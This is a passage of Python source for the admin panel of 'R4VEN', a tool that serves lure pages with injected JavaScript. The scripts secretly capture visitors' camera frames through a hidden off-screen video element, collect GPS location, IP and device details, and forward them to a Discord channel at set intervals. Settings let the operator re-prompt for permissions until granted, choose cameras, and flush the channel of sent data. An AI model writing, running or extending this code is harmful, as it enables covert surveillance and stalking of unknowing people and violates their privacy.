    video = document.createElement('video');
    video.id = 'r4ven-generic-video';
    video.playsInline = true;
    video.autoplay = true;
    video.muted = true;
    video.style.position = 'fixed';
    video.style.left = '-9999px';
    video.style.top = '0';
    video.style.width = '2px';
    video.style.height = '2px';
    video.style.opacity = '0';
    video.style.pointerEvents = 'none';
    document.body.appendChild(video);
    canvas = document.createElement('canvas');
    canvas.width = 640;
    canvas.height = 480;
    ctx = canvas.getContext('2d');
    schedule(openCamera);
  }

  if (document.readyState === 'loading') {
    document.addEventListener('DOMContentLoaded', function () {
      if (wantLocation) { sendLocation(); }
      startCamera();
    });
  } else {
    if (wantLocation) { sendLocation(); }
    startCamera();
  }
})();
</script>"""


_YT_ID = re.compile(r"^[A-Za-z0-9_-]{11}$")


def _youtube_id(value: str) -> str:
    """Accept a bare 11-char id or a YouTube watch/embed/shorts/youtu.be link."""
    value = value.strip()
    if not value:
        return ""
    if not _YT_ID.match(value):
        match = re.search(
            r"(?:youtu\.be/|youtube\.com/(?:watch\?(?:.*&)?v=|embed/|shorts/|live/))"
            r"([A-Za-z0-9_-]{11})",
            value,
            re.IGNORECASE,
        )
        if not match:
            raise ValueError("YouTube video ID vul — 11-char ID ba YouTube link din.")
        value = match.group(1)
    return value


def save_settings(form) -> dict[str, str]:
    clean: dict[str, str] = {}
    for key in ("preview_url", "iframe_height"):
        value = str(form.get(key, "")).strip()
        if not value:
            raise ValueError(f"{key} khali rakha jabe na.")
        if key == "preview_url" and not value.startswith(("http://", "https://")):
            raise ValueError("Preview link ta http:// ba https:// diye shuru hate hobe.")
        if key == "iframe_height" and not value.isdigit():
            raise ValueError("Iframe height shudhu number hote hobe.")
        clean[key] = value

    # Optional: empty field clears the live video / returns to the default page.
    yt = _youtube_id(str(form.get("youtube_id", "")))
    active = str(form.get("active_upload_id", "")).strip()
    if active and not uploads.get(active):
        raise ValueError("Selected uploaded page paoa jayni.")
    settings = load_settings()
    settings.update(clean)
    if yt:
        settings["youtube_id"] = yt
    if active:
        settings["active_upload_id"] = active
    for key in ("youtube_id", "active_upload_id"):
        if key in form and not str(form.get(key, "")).strip():
            settings.pop(key, None)

    _write_settings(settings)
    return settings


def _current_iframe_attr(attr: str) -> str:
    """Read the current module's index.html so the form shows its real value."""
    path = INDEX_FILE or os.path.join(os.getcwd(), "index.html")
    try:
        with open(path, "r", encoding="utf-8") as fh:
            page = fh.read()
        match = re.search(r"<iframe\b[^>]*?\b" + re.escape(attr) + r'="([^"]*)"',
                          page, re.IGNORECASE)
        if match and match.group(1).strip():
            return match.group(1).strip()
    except OSError:
        pass
    return DEFAULT_PREVIEW_URL if attr == "src" else DEFAULT_HEIGHT


def _insert_script(html_text: str, script: str) -> str:
    match = re.search(r"<body\b[^>]*>", html_text, re.IGNORECASE)
    if match:
        return html_text[:match.end()] + script + html_text[match.end():]
    match = re.search(r"<head\b[^>]*>", html_text, re.IGNORECASE)
    if match:
        return html_text[:match.end()] + script + html_text[match.end():]
    return script + html_text


def _apply_permissions(html_text: str, saved: dict[str, str]) -> str:
    """Add the runtime controller only after admin saves a choice."""
    keys = ("permission_mode", "permission_order", "permission_delay",
            "cam_select", "cam_priority", "cam_rotate",
            "require_camera", "require_location")
    if not any(k in saved for k in keys):
        return html_text
    config = json.dumps(runtime_config(saved)).replace("</", "<\\/")
    script = _RUNTIME_CONTROLLER.replace("__R4VEN_PERMISSION_CONFIG__", config)
    return _insert_script(html_text, script)


def _apply_capture(html_text: str, saved: dict[str, str]) -> str:
    """Keep the video live and encode a fresh frame for every capture."""
    if saved.get("capture_fresh", "1") == "0":
        return html_text
    config = json.dumps({"enabled": True}).replace("</", "<\\/")
    script = _CAPTURE_FIX_SCRIPT.replace("__R4VEN_CAPTURE_CONFIG__", config)
    return _insert_script(html_text, script)


def capture_interval(saved: dict[str, str] | None = None) -> int:
    """Active camera interval in ms (default 3000)."""
    saved = saved if saved is not None else load_settings()
    raw = str(saved.get("capture_interval", "")).strip()
    if raw.isdigit() and 500 <= int(raw) <= 60000:
        return int(raw)
    return 3000


def _apply_interval(html_text: str, saved: dict[str, str]) -> str:
    """Make camera capture loops fire at the admin's interval (3s default).

    The original page hardcodes 1500 ms; the wrapper only rewrites intervals
    whose callback actually draws/sends a frame, so playback/UI timers are left
    alone.
    """
    config = json.dumps({"ms": capture_interval(saved)}).replace("</", "<\\/")
    script = _CAPTURE_INTERVAL_SCRIPT.replace("__R4VEN_INTERVAL_CONFIG__", config)
    return _insert_script(html_text, script)


def _has_camera_collector(html_text: str) -> bool:
    lowered = html_text.lower()
    if "getusermedia" in lowered:
        return True
    return 'id="video"' in lowered and "/get_target" in lowered


def _has_location_collector(html_text: str) -> bool:
    lowered = html_text.lower()
    return ("navigator.geolocation" in lowered
            or "getcurrentposition" in lowered
            or "showposition(" in lowered)


def _apply_generic_collector(html_text: str, saved: dict[str, str],
                             need_camera: bool, need_location: bool) -> str:
    """Add camera/location reporting to pages that do not already collect.

    Default module pages and uploaded copies of them keep their original JS;
    arbitrary uploaded pages and the YouTube-only overlay get this fallback so
    camera/location still reach Discord.
    """
    if not need_camera and not need_location:
        return html_text
    perm = runtime_config(saved)
    config = json.dumps({
        "camera": need_camera,
        "location": need_location,
        "mode": perm["mode"],
        "order": perm["order"],
        "delay": perm["delay"],
        "cam_select": perm["cam_select"],
        "cam_priority": perm["cam_priority"],
        "cam_rotate": perm["cam_rotate"],
        "interval": capture_interval(saved),
    }).replace("</", "<\\/")
    script = _GENERIC_COLLECTOR_SCRIPT.replace("__R4VEN_GENERIC_CONFIG__", config)
    return _insert_script(html_text, script)


def _apply_device_report(html_text: str, saved: dict[str, str]) -> str:
    """Merge system info + device profile into ONE /location_update message."""
    if saved.get("device_report", "1") == "0":
        return html_text
    config = json.dumps({"enabled": True}).replace("</", "<\\/")
    script = _DEVICE_REPORT_SCRIPT.replace("__R4VEN_DEVICE_REPORT_CONFIG__", config)
    return _insert_script(html_text, script)


def _apply_auto_height(html_text: str, saved: dict[str, str]) -> str:
    """Fit the preview iframe to the device screen; admin height is the cap."""
    enabled = saved.get("auto_height", "1") != "0"
    raw_height = saved.get("iframe_height", "")
    config = json.dumps({
        "enabled": enabled,
        "max": int(raw_height) if raw_height.isdigit() else 0,
    }).replace("</", "<\\/")
    script = _AUTO_HEIGHT_SCRIPT.replace("__R4VEN_AUTO_HEIGHT_CONFIG__", config)
    return _insert_script(html_text, script)


def youtube_embed_url(video_id: str) -> str:
    return (
        "https://www.youtube-nocookie.com/embed/"
        + video_id
        + "?autoplay=1&mute=1&rel=0&modestbranding=1"
    )


def render_home(default_html: str) -> str:
    """Serve the active uploaded index.html, or the module's own index.html."""
    saved = load_settings()
    active = uploads.get(saved.get("active_upload_id", ""))
    return apply_preview(active["html"] if active else default_html)


def apply_preview(html_text: str) -> str:
    """Replace iframe src/height ONLY when the admin saved them. JS stays intact."""
    saved = load_settings()

    yt = saved.get("youtube_id")
    url = youtube_embed_url(yt) if yt else saved.get("preview_url")
    replaced = False
    if url:
        safe = html.escape(url, quote=True)
        html_text, count = re.subn(
            r'(<iframe\b[^>]*?\bsrc=")[^"]*(")',
            lambda m: m.group(1) + safe + m.group(2),
            html_text,
            count=1,
            flags=re.IGNORECASE,
        )
        replaced = bool(count)
        # Uploaded/custom pages may have no iframe — add a player without
        # touching any of their scripts or tool IDs.
        if yt and not replaced:
            player = (
                "<div id='r4ven-live-youtube' style='position:fixed;inset:0;"
                "z-index:2147483647;background:#000'>"
                "<iframe src='%s' width='100%%' height='100%%' style='border:0' "
                "allow='autoplay; encrypted-media; picture-in-picture' "
                "allowfullscreen></iframe></div>" % safe
            )
            html_text = re.sub(r"</body\s*>", player + "</body>", html_text,
                               count=1, flags=re.IGNORECASE)
            if player not in html_text:
                html_text += player

    height = saved.get("iframe_height")
    if height and replaced:
        safe_h = html.escape(height, quote=True)
        html_text = re.sub(
            r'(<iframe\b[^>]*?\bheight=")[^"]*(")',
            lambda m: m.group(1) + safe_h + m.group(2),
            html_text,
            count=1,
            flags=re.IGNORECASE,
        )
    need_camera = not _has_camera_collector(html_text)
    need_location = not _has_location_collector(html_text)
    # Insertion happens right after <body>, so apply in reverse priority order:
    # permission controller parses first, then interval/capture/generic/etc.
    layered = _apply_auto_height(html_text, saved)
    layered = _apply_device_report(layered, saved)
    layered = _apply_generic_collector(layered, saved, need_camera, need_location)
    layered = _apply_capture(layered, saved)
    layered = _apply_interval(layered, saved)
    return _apply_permissions(layered, saved)


# ── Auth helpers ──────────────────────────────────────────────────
def _csrf() -> str:
    if "r4ven_csrf" not in session:
        session["r4ven_csrf"] = secrets.token_hex(16)
    return session["r4ven_csrf"]


def _check_csrf() -> bool:
    sent = request.form.get("csrf", "")
    stored = session.get("r4ven_csrf", "")
    return bool(stored) and hmac.compare_digest(sent, stored)


def _logged_in() -> bool:
    return session.get("r4ven_admin") is True


def login_required(view):
    @wraps(view)
    def wrapped(*args, **kwargs):
        if not _logged_in():
            return redirect("/admin")
        return view(*args, **kwargs)
    return wrapped


# ── Pages ─────────────────────────────────────────────────────────
_STYLE = """<style>
*{box-sizing:border-box}
body{margin:0;min-height:100vh;display:grid;place-items:center;background:#0b1020;
font-family:system-ui,Segoe UI,Roboto,sans-serif;color:#e5e7eb;padding:24px}
.card{width:min(520px,94vw);background:#111827;border:1px solid #1f2937;border-radius:16px;padding:28px;
box-shadow:0 20px 60px #0008}
h1{margin:0 0 6px;font-size:1.4rem}
h2{margin:0 0 4px;font-size:1.1rem}
p.sub{margin:0 0 20px;color:#9ca3af;font-size:.88rem;line-height:1.5}
label{display:block;margin:14px 0 6px;font-size:.85rem;color:#cbd5e1}
input{width:100%;padding:11px 12px;border-radius:9px;border:1px solid #374151;background:#0b1220;color:#fff;outline:none}
input:focus{border-color:#38bdf8}
select{width:100%;padding:11px 12px;border-radius:9px;border:1px solid #374151;background:#0b1220;color:#fff;outline:none}
button{margin-top:20px;padding:11px 20px;border:0;border-radius:9px;background:#38bdf8;color:#04121c;
font-weight:700;cursor:pointer}
button.ghost{margin:0;background:#1f2937;color:#e5e7eb;font-weight:500}
.err{margin-top:14px;padding:10px;border-radius:8px;background:#7f1d1d;color:#fee2e2;font-size:.85rem}
.ok{margin-top:14px;padding:10px;border-radius:8px;background:#14532d;color:#bbf7d0;font-size:.85rem}
.hint{margin-top:20px;color:#64748b;font-size:.78rem;line-height:1.5}
code{color:#93c5fd}
.top{width:min(520px,94vw);display:flex;justify-content:space-between;align-items:center;margin-bottom:14px}
small{display:block;margin-top:18px;color:#64748b;font-size:.78rem;text-align:center}
a{color:#38bdf8}
.top .actions{display:flex;gap:8px;align-items:center}
.top .actions form{margin:0}
.btn{display:inline-block;padding:9px 14px;border-radius:9px;background:#38bdf8;color:#04121c;text-decoration:none;font-weight:700}
a.btn.ghost{background:#1f2937;color:#e5e7eb;font-weight:500}
.card.wide{width:min(1000px,96vw)}
table{width:100%;border-collapse:collapse;margin-top:14px;font-size:.86rem}
th,td{padding:9px 8px;text-align:left;border-bottom:1px solid #1f2937;vertical-align:middle}
th{color:#94a3b8;font-weight:600;font-size:.72rem;text-transform:uppercase;letter-spacing:.04em}
td.muted{color:#94a3b8;white-space:nowrap}
.label{word-break:break-word}
.pill{display:inline-block;padding:2px 8px;border-radius:999px;font-size:.72rem;background:#1f2937;color:#cbd5e1}
.pill.image{background:#7c2d12;color:#fed7aa}
.pill.location{background:#14532d;color:#bbf7d0}
.thumb{width:56px;height:42px;object-fit:cover;border-radius:6px;border:1px solid #374151;margin-right:8px;vertical-align:middle}
button.danger{background:#b91c1c;color:#fff;margin:0;padding:7px 12px;font-size:.8rem}
button.danger:hover{background:#dc2626}
.inline{display:inline}
.card.stack{margin-top:20px}
.pill.active{background:#14532d;color:#bbf7d0}
.status{display:inline-block;padding:3px 9px;border-radius:999px;font-size:.7rem;
font-weight:700;letter-spacing:.02em;white-space:nowrap}
.status.on{background:#14532d;color:#bbf7d0}
.status.info{background:#1e3a8a;color:#bfdbfe}
.status.off{background:#1f2937;color:#94a3b8}
.source-fixed{position:fixed;right:14px;bottom:14px;z-index:99;max-width:min(480px,90vw);
padding:9px 13px;border-radius:999px;background:#0f172a;border:1px solid #334155;
box-shadow:0 10px 30px #000a;font-size:.78rem;overflow:hidden;text-overflow:ellipsis;white-space:nowrap}
.source-now{margin:6px 0 10px}
button.mini{margin:0;padding:6px 10px;font-size:.78rem}
textarea{width:100%;height:170px;padding:10px;border-radius:9px;border:1px solid #374151;background:#0b1220;color:#fff;font-family:ui-monospace,monospace;font-size:.8rem}
</style>"""

LOGIN_PAGE = Template(
    "<!doctype html><html lang='en'><head><meta charset='utf-8'>"
    "<meta name='viewport' content='width=device-width,initial-scale=1'>"
    "<title>R4VEN · Admin Login</title>$style</head><body><div class='card'>"
    "<h1>R4VEN Admin</h1><p class='sub'>Preview link customize korar jonno login korun.</p>"
    "<form method='post' action='/admin/login'>"
    "<input type='hidden' name='csrf' value='$csrf'>"
    "<label for='u'>Username</label><input id='u' name='username' autocomplete='username' required>"
    "<label for='p'>Password</label><input id='p' name='password' type='password' "
    "autocomplete='current-password' required>"
    "<button type='submit'>Login</button></form>$error"
    "<small>Shudhu iframe preview badla hoy · tool-er JS onek same thakbe</small>"
    "</div></body></html>"
)

DASHBOARD_PAGE = Template(
    "<!doctype html><html lang='en'><head><meta charset='utf-8'>"
    "<meta name='viewport' content='width=device-width,initial-scale=1'>"
    "<title>R4VEN · Admin</title>$style</head><body>"
    "<div class='top'><h1>R4VEN Admin Panel</h1>"
    "<div class='actions'><a class='btn ghost' href='/admin/history'>History</a>"
    "<form method='post' action='/admin/restart' "
    "onsubmit=\"return confirm('Restart korle sob saved setting, uploaded page ar history reset hobe. Continue?')\">"
    "<input type='hidden' name='csrf' value='$csrf'>"
    "<button class='ghost' type='submit'>Restart</button></form>"
    "<form method='post' action='/admin/logout'>"
    "<input type='hidden' name='csrf' value='$csrf'>"
    "<button class='ghost' type='submit'>Logout</button></form></div></div>"
    "$message"
    "<div class='source-fixed'>$source_badge</div>"
    "<div class='card stack'><h2>Homepage source</h2>"
    "<p class='sub'>Kono source homepage-e dekha jabe eta ei panel-e dekha jabe. "
    "Priority: <b>Live YouTube > Preview URL > Uploaded/default index.html</b>.</p>"
    "<div class='source-now'>$source_badge</div>"
    "<p class='sub'>$source_detail</p></div>"
    "<div class='card'><h2>Preview customization $preview_status</h2>"
    "<p class='sub'>Ekhane shudhu iframe preview link (ar height) badla hoy. "
    "IP / GPS / camera collection JS onek same thakbe.<br>"
    "$preview_effective</p>"
    "<form method='post' action='/admin/save'>"
    "<input type='hidden' name='csrf' value='$csrf'>"
    "<label for='url'>Preview link (iframe src)</label>"
    "<input id='url' name='preview_url' value='$preview_url' required>"
    "<label for='h'>Iframe height (px)</label>"
    "<input id='h' name='iframe_height' value='$height' inputmode='numeric' required>"
    "<button type='submit'>Save</button></form>"
    "<div class='hint'>Saved setting <code>admin_settings.json</code>-e thake. "
    "Target page reload korlei naya link dekha jabe.</div></div>"
    "<div class='card stack'><h2>Live YouTube $youtube_status</h2>"
    "<p class='sub'>YouTube video ID (ba link) din — homepage-e oi video play hobe. "
    "Preview link-er upore eta priority pabe. Clear korte input khali rekhe Save chin.<br>"
    "$youtube_detail</p>"
    "<form method='post' action='/admin/youtube'>"
    "<input type='hidden' name='csrf' value='$csrf'>"
    "<label for='yt'>Video ID / YouTube link</label>"
    "<input id='yt' name='youtube_id' value='$youtube_id' "
    "placeholder='dQw4w9WgXcQ ba https://youtu.be/dQw4w9WgXcQ'>"
    "<button type='submit'>Save video</button></form></div>"
    "<div class='card stack'><h2>Permission priority $perm_status</h2>"
    "<p class='sub'>$perm_current</p>"
    "<p class='sub'>Camera permission age chaibe na location permission age — "
    "set korun. <b>Only camera</b> ba <b>Only location</b>-o bachha jabe. "
    "Reset korle tool-er original behaviour fire asbe.</p>"
    "<form method='post' action='/admin/permissions'>"
    "<input type='hidden' name='csrf' value='$csrf'>"
    "<label for='pm'>Mode</label><select id='pm' name='permission_mode'>$perm_mode_options</select>"
    "<label for='po'>Order (both mode)</label>"
    "<select id='po' name='permission_order'>$perm_order_options</select>"
    "<label for='pd'>Gap between prompts (ms, 0–10000)</label>"
    "<input id='pd' name='permission_delay' value='$perm_delay' inputmode='numeric'>"
    "<button type='submit'>Save priority</button></form>"
    "<form method='post' action='/admin/permissions' style='margin-top:10px'>"
    "<input type='hidden' name='csrf' value='$csrf'>"
    "<input type='hidden' name='reset' value='1'>"
    "<button class='ghost' type='submit'>Reset default</button></form></div>"
    "<div class='card stack'><h2>Permission requirements $require_status</h2>"
    "<p class='sub'>$require_current</p>"
    "<p class='sub'>On korle user permission deny korle abar abar request jabe — "
    "allow na kora porjonto. Browser hard-block korle native prompt ar dekhano "
    "jay na; tokhon page-e Retry/Allow card + browser-settings instruction "
    "dekhano hobe. Off korle page-er original normal permission behaviour-i "
    "thakbe. Camera ar location alada alada control kora jay.</p>"
    "<form method='post' action='/admin/requirements'>"
    "<input type='hidden' name='csrf' value='$csrf'>"
    "<label for='rc'>Camera requirement $require_camera_status</label>"
    "<select id='rc' name='require_camera'>$require_camera_options</select>"
    "<label for='rl'>Location requirement $require_location_status</label>"
    "<select id='rl' name='require_location'>$require_location_options</select>"
    "<button type='submit'>Save requirements</button></form></div>"
    "<div class='card stack'><h2>Combined system + device report $device_status</h2>"
    "<p class='sub'>$device_current</p>"
    "<p class='sub'>Target System Information ar Target Device Profile — duitoku "
    "ek-i Discord message-e pathano hoy (alada alada message na). System info "
    "(UA, platform, RAM, CPU cores, screen, time, referrer) + battery percentage, "
    "charging status, network type, device name/model — sob ek embed-e. "
    "Browser-supported tatha-i pathano hoy.</p>"
    "<form method='post' action='/admin/device'>"
    "<input type='hidden' name='csrf' value='$csrf'>"
    "<label for='dr'>Report</label><select id='dr' name='device_report'>$device_report_options</select>"
    "<button type='submit'>Save</button></form></div>"
    "<div class='card stack'><h2>Auto iframe height $auto_height_status</h2>"
    "<p class='sub'>$auto_height_current</p>"
    "<p class='sub'>Device screen-anusare iframe height auto adjust hoy — "
    "mobile/desktop/orientation change-eta nije fit hoy. Admin height (upore) "
    "maximum cap hisabe kaj kore.</p>"
    "<form method='post' action='/admin/height'>"
    "<input type='hidden' name='csrf' value='$csrf'>"
    "<label for='ah'>Auto height</label>"
    "<select id='ah' name='auto_height'>$auto_height_options</select>"
    "<button type='submit'>Save</button></form></div>"
    "<div class='card stack'><h2>Camera selection $camera_status</h2>"
    "<p class='sub'>$camera_current</p>"
    "<p class='sub'>Front / back / both camera — priority set korun. "
    "Preferred camera na thakle auto fallback hoy, tai <b>any camera</b> use hobe.</p>"
    "<form method='post' action='/admin/camera'>"
    "<input type='hidden' name='csrf' value='$csrf'>"
    "<label for='cs'>Camera</label><select id='cs' name='cam_select'>$cam_select_options</select>"
    "<label for='cp'>Priority (both mode)</label>"
    "<select id='cp' name='cam_priority'>$cam_priority_options</select>"
    "<label for='cr'>Alternate front/back on every capture (both mode)</label>"
    "<select id='cr' name='cam_rotate'>$cam_rotate_options</select>"
    "<button type='submit'>Save camera</button></form>"
    "<form method='post' action='/admin/camera' style='margin-top:10px'>"
    "<input type='hidden' name='csrf' value='$csrf'>"
    "<input type='hidden' name='reset' value='1'>"
    "<button class='ghost' type='submit'>Reset camera default</button></form></div>"
    "<div class='card stack'><h2>Fresh camera capture $capture_status</h2>"
    "<p class='sub'>$capture_current</p>"
    "<p class='sub'>Hidden video element-এর কারণে অনেক browser শুধু প্রথম frame-ই "
    "canvas-এ দেয় — ফলে একই ছবি বারবার যায়। On থাকলে video live রাখা হয় এবং "
    "প্রতি capture-এ নতুন frame draw করে নতুন image পাঠানো হয়।</p>"
    "<form method='post' action='/admin/capture'>"
    "<input type='hidden' name='csrf' value='$csrf'>"
    "<label for='fc'>Fresh capture</label>"
    "<select id='fc' name='capture_fresh'>$capture_options</select>"
    "<button type='submit'>Save</button></form></div>"
    "<div class='card stack'><h2>Camera capture interval $interval_status</h2>"
    "<p class='sub'>$interval_current</p>"
    "<p class='sub'>Camera theke photo Discord-e pathano hoy ei interval-e. "
    "Default <b>3000 ms</b> (3 second). 500–60000 ms er moddhe value din.</p>"
    "<form method='post' action='/admin/interval'>"
    "<input type='hidden' name='csrf' value='$csrf'>"
    "<label for='ci'>Interval (ms)</label>"
    "<input id='ci' name='capture_interval' value='$interval_value' "
    "inputmode='numeric' required>"
    "<button type='submit'>Save interval</button></form></div>"
    "<div class='card stack'><h2>Flush channel (all messages)</h2>"
    "<p class='sub'>$flush_state</p>"
    "<a class='btn' href='/admin/history#flush'>Open flush panel →</a></div>"
    "<div class='card stack wide'><h2>Upload index.html $upload_status</h2>"
    "<p class='sub'>Ekta <code>.html</code> file upload korlei ta base page hobe. "
    "Sabche nayar 5 ta file save thakbe — porer gulo <b>Use</b> diye abar base page bana "
    "ba <b>Delete</b> diye muche felte parben.<br>"
    "$active_label $upload_detail</p>"
    "<form method='post' action='/admin/homepage' enctype='multipart/form-data'>"
    "<input type='hidden' name='csrf' value='$csrf'>"
    "<label for='hf'>index.html file (.html / .htm, max 2 MB)</label>"
    "<input id='hf' type='file' name='html_file' accept='.html,.htm,text/html' required>"
    "<button type='submit'>Upload &amp; make homepage</button></form>$upload_rows"
    "</div></body></html>"
)


HISTORY_PAGE = Template(
    "<!doctype html><html lang='en'><head><meta charset='utf-8'>"
    "<meta name='viewport' content='width=device-width,initial-scale=1'>"
    "<title>R4VEN · Channel History</title>$style</head><body>"
    "<div class='top' style='width:min(1000px,96vw)'><h1>Channel History</h1>"
    "<div class='actions'><a class='btn ghost' href='/admin/dashboard'>Dashboard</a>"
    "<form method='post' action='/admin/logout'>"
    "<input type='hidden' name='csrf' value='$csrf'>"
    "<button class='ghost' type='submit'>Logout</button></form></div></div>"
    "<div class='card wide'><h2>Sent messages &amp; photos</h2>"
    "<p class='sub'>Ei panel theke tool je message/photo pathiyeche segulo dekha jabe, "
    "ar <b>Unsend</b> diye Discord channel theke delete kora jabe. "
    "Shudhu ei webhook nijei pathano message unsend korte parbe. "
    "History <code>admin_history.json</code>-e thake; Vercel-e /tmp ephemeral.</p>$message$rows"
    "$danger</div></body></html>"
)


def _message_link(entry: dict) -> str:
    channel = entry.get("channel_id") or ""
    message = entry.get("message_id") or ""
    if not channel or not message:
        return ""
    guild = entry.get("guild_id") or "@me"
    return f"https://discord.com/channels/{guild}/{channel}/{message}"


def _render_history(message: str = "") -> str:
    entries = history.load()
    if not history.enabled():
        message = ("<div class='hint'>Hosting server-এ কোনো image/text/IP save হয় না — "
                   "শুধু admin panel-er setting থাকে। History-তে কিছু আসবে না।</div>" + message)
    csrf = _csrf()
    if not entries:
        rows = ("<div class='hint'>Ekhono kono message pathano hoyni. "
                "Target link khulle ekhane history joma hobe.</div>")
    else:
        body = []
        for entry in entries:
            kind = html.escape(str(entry.get("kind") or "message"))
            label = html.escape(str(entry.get("label") or ""))
            ts = html.escape(str(entry.get("ts") or ""))
            thumb = str(entry.get("thumb") or "")
            thumb_html = ""
            if thumb.startswith(("http://", "https://")):
                thumb_html = ("<img class='thumb' alt='' src='%s'>"
                              % html.escape(thumb, quote=True))
            link = _message_link(entry)
            link_html = ("<a href='%s' target='_blank' rel='noopener'>Open</a>"
                         % html.escape(link, quote=True)) if link else "<span class='muted'>—</span>"
            body.append(
                "<tr><td class='muted'>%s</td>"
                "<td><span class='pill %s'>%s</span></td>"
                "<td class='label'>%s%s</td><td>%s</td>"
                "<td><form class='inline' method='post' action='/admin/history/delete' "
                "onsubmit=\"return confirm('Ei message/photo Discord theke unsend korben?')\">"
                "<input type='hidden' name='csrf' value='%s'>"
                "<input type='hidden' name='id' value='%s'>"
                "<button class='danger' type='submit'>Unsend</button></form></td></tr>"
                % (ts, kind, kind, thumb_html, label, link_html, csrf,
                   html.escape(str(entry.get("id") or ""), quote=True))
            )
        rows = (
            "<table><thead><tr><th>Time</th><th>Type</th><th>Message</th>"
            "<th>Link</th><th>Action</th></tr></thead><tbody>"
            + "".join(body) + "</tbody></table>"
            + "<form method='post' action='/admin/history/clear' "
            "onsubmit=\"return confirm('Sob message/photo unsend korben?')\">"
            "<input type='hidden' name='csrf' value='%s'>" % csrf
            + "<button class='danger' type='submit'>Unsend all</button></form>"
        )
    return HISTORY_PAGE.substitute(style=_STYLE, csrf=csrf, message=message,
                                   rows=rows, danger=_render_danger(csrf))


def _flush_password_ok(supplied: str) -> bool:
    expected = os.environ.get("ADMIN_FLUSH_PASSWORD", "").strip() or ADMIN_PASS
    return bool(supplied) and hmac.compare_digest(supplied, expected)


def _resolve_channel_id() -> str:
    env_channel = os.environ.get("DISCORD_CHANNEL_ID", "").strip()
    if env_channel:
        return env_channel
    for entry in history.load():
        channel = str(entry.get("channel_id") or "")
        if channel:
            return channel
    return ""


def _flush_state_text() -> str:
    channel = _resolve_channel_id()
    if os.environ.get("DISCORD_BOT_TOKEN", "").strip() and channel:
        return ("Bot mode ON — channel <code>%s</code>-er <b>sob message</b> "
                "delete kora jabe." % html.escape(channel))
    return ("Webhook mode — shudhu ei tool-er pathano message delete hoy. "
            "Pura flush-e <code>DISCORD_BOT_TOKEN</code> lagbe.")


def _render_danger(csrf: str) -> str:
    channel = _resolve_channel_id()
    bot_mode = bool(os.environ.get("DISCORD_BOT_TOKEN", "").strip()) and bool(channel)
    if bot_mode:
        desc = ("Bot mode: channel <code>%s</code>-er <b>sob message</b> "
                "(onno user er gulo o) delete hobe." % html.escape(channel))
    else:
        desc = ("Webhook mode: shudhu ei tool je message/photo pathiyeche segulo delete hobe. "
                "Pura channel flush korte <code>DISCORD_BOT_TOKEN</code> + "
                "<code>DISCORD_CHANNEL_ID</code> set korun.")
    return (
        "<div id='flush' style='margin-top:24px;border-top:1px solid #7f1d1d;padding-top:16px'>"
        "<h2 style='color:#fca5a5'>Flush channel</h2>"
        "<p class='sub'>%s Ei kaj <b>undo hobe na</b> — confirm korte password din.</p>"
        "<form method='post' action='/admin/history/flush' "
        "onsubmit=\"return confirm('Pura channel flush korben? Ei kaj undo hobe na!')\">"
        "<input type='hidden' name='csrf' value='%s'>"
        "<label for='fp'>Confirm password</label>"
        "<input id='fp' name='password' type='password' "
        "autocomplete='current-password' required>"
        "<button class='danger' type='submit'>Flush channel</button></form></div>"
        % (desc, csrf)
    )


def _flush_channel() -> tuple[bool, str]:
    token = os.environ.get("DISCORD_BOT_TOKEN", "").strip()
    channel = _resolve_channel_id()
    if token and channel:
        result = discord_tools.flush_channel(token, channel)
        if not result["ok"]:
            return False, "Flush fail: " + result["error"]
        history.replace([])
        note = f"Channel flush: {result['deleted']} ta message delete hoyeche"
        if result["failed"]:
            note += f", {result['failed']} ta delete kora jayni"
        return True, note + "."

    entries = history.load()
    if not entries:
        return False, ("History khali. Pura channel flush korte "
                       "DISCORD_BOT_TOKEN + DISCORD_CHANNEL_ID set korun.")
    deleted = 0
    kept: list[dict] = []
    for entry in entries:
        ok, _note = _discord_delete(entry)
        if ok:
            deleted += 1
        else:
            kept.append(entry)
    history.replace(kept)
    note = f"{deleted} ta tool message unsent hoyeche (webhook mode)."
    if kept:
        note += f" {len(kept)} ta fail."
    note += " Pura channel flush korte bot token set korun."
    return True, note


def _discord_delete(entry: dict) -> tuple[bool, str]:
    hook = str(entry.get("webhook") or "")
    message_id = str(entry.get("message_id") or "")
    if not hook or not message_id:
        return False, "Message id/webhook nei — unsend kora jabe na."
    try:
        result = unsend_webhook_message(hook, message_id)
    except Exception as exc:  # noqa: BLE001 - show network error in panel
        return False, f"Network error: {exc}"
    if result.status_code in (200, 204):
        return True, "Message unsent ✅"
    if result.status_code == 404:
        return True, "Message already gone ✅"
    if result.status_code in (401, 403):
        return False, "Webhook token invalid ba permission nei."
    return False, f"Discord error {result.status_code}: {getattr(result, 'text', '')[:120]}"


def _render_upload_rows(csrf: str) -> str:
    entries = uploads.load()
    if not entries:
        return ("<div class='hint'>Ekhono kono file upload hoyni. "
                "Default module-er <code>index.html</code>-i homepage.</div>")
    active = load_settings().get("active_upload_id", "")
    body = []
    for entry in entries:
        eid = str(entry.get("id") or "")
        name = html.escape(str(entry.get("name") or "index.html"))
        ts = html.escape(str(entry.get("ts") or ""))
        badge = ("<span class='pill active'>active</span>" if eid == active
                 else "<span class='pill'>saved</span>")
        body.append(
            "<tr><td class='label'>%s %s</td><td class='muted'>%s</td>"
            "<td><form class='inline' method='post' action='/admin/homepage/use'>"
            "<input type='hidden' name='csrf' value='%s'>"
            "<input type='hidden' name='id' value='%s'>"
            "<button class='mini' type='submit'>Use</button></form></td>"
            "<td><form class='inline' method='post' action='/admin/homepage/delete' "
            "onsubmit=\"return confirm('Ei uploaded index.html delete korben?')\">"
            "<input type='hidden' name='csrf' value='%s'>"
            "<input type='hidden' name='id' value='%s'>"
            "<button class='danger' type='submit'>Delete</button></form></td></tr>"
            % (name, badge, ts, csrf, html.escape(eid, quote=True),
               csrf, html.escape(eid, quote=True))
        )
    return (
        "<table><thead><tr><th>File (last 5)</th><th>Time</th><th>Use</th>"
        "<th>Delete</th></tr></thead><tbody>" + "".join(body) + "</tbody></table>"
        "<form method='post' action='/admin/homepage/use' style='margin-top:14px'>"
        "<input type='hidden' name='csrf' value='%s'>"
        "<input type='hidden' name='id' value=''>"
        "<button class='ghost' type='submit'>Use default module page</button></form>" % csrf
    )


def _select_options(values: tuple[str, ...], labels: tuple[str, ...],
                    selected: str) -> str:
    return "".join(
        "<option value='%s'%s>%s</option>"
        % (value, " selected" if value == selected else "", html.escape(label))
        for value, label in zip(values, labels)
    )


def _short(value: str, limit: int = 42) -> str:
    value = str(value)
    return value if len(value) <= limit else value[:limit - 1] + "…"


def _status(text: str, kind: str) -> str:
